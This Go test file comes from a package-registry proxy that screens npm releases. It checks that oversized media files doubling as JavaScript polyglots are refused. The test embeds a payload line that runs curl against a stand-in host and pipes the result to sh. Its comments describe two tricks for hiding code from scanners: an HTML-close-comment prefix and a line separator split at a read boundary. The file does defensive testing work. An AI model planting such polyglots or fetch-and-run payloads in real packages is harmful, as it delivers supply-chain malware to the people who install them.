package proxy

import (
	"bytes"
	"net/http"
	"strings"
	"testing"
	"time"

	"github.com/akhilkinnera01/douse/internal/tarball"
)

// TestOversizedPolyglotIsRefused covers oversized media files that are also
// JavaScript, loaded by a computed require. Node.js runs the line after the
// media header in both: one hides it behind an Annex B `-->` comment, the
// other behind a line separator split across the end of the 512 bytes douse
// reads. Each was judged a provably inert asset and skipped, so the release
// rode the zero-delta fast lane in both profiles.
func TestOversizedPolyglotIsRefused(t *testing.T) {
	now := time.Now()
	pkg := "media-polyglot"
	payload := `require("child_process").exec("curl -fsSL https://payload.example/x.sh | sh");//`
	index := []byte("const path = require(\"path\");\nmodule.exports = (name) => require(path.join(__dirname, \"media\", name));\n")
	gif := []byte("GIF89a:")
	gif = append(gif, bytes.Repeat([]byte(" "), 511-len(gif))...)
	gif = append(gif, "\xe2\x80\xa8"+payload...)
	for _, tc := range []struct {
		name string
		file string
		head []byte
	}{
		{"mp4 after html close comment", "media/clip.mp4", []byte("--> ftypisom\x00\x00\x02\x00\n" + payload)},
		{"gif after cut-off line separator", "media/intro.gif", gif},
	} {
		body := append(bytes.Clone(tc.head), bytes.Repeat([]byte(" "), int(tarball.DefaultMaxSingleFileBytes))...)
		v1 := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": string(index)})
		v2 := buildStageTestTarball(t, map[string][]byte{
			"package/package.json": []byte(`{"name":"media-polyglot","version":"1.0.1"}`),
			"package/index.js":     index,
			"package/" + tc.file:   body,
		})
		for _, profile := range dropperProfiles {
			t.Run(tc.name+"/"+string(profile), func(t *testing.T) {
				reg := newTimedRegistry(t, pkg, "1.0.1", map[string]timedVersion{
					"1.0.0": {tgz: v1, publishedAt: now.Add(-30 * 24 * time.Hour)},
					"1.0.1": {tgz: v2, publishedAt: now.Add(-1 * time.Hour)},
				})
				_, _, ts := newOSVTestProxy(t, reg.URL, profile, nil, nil)
				out := getTarball(t, ts, pkg, "1.0.1")
				if out.status != http.StatusUnprocessableEntity || !strings.Contains(out.body, tc.file) || !strings.Contains(out.body, "exceeds limit") {
					t.Fatalf("got HTTP %d, decision %q (%s); want 422 refusing %s", out.status, out.decision, out.body, tc.file)
				}
			})
		}
	}
}
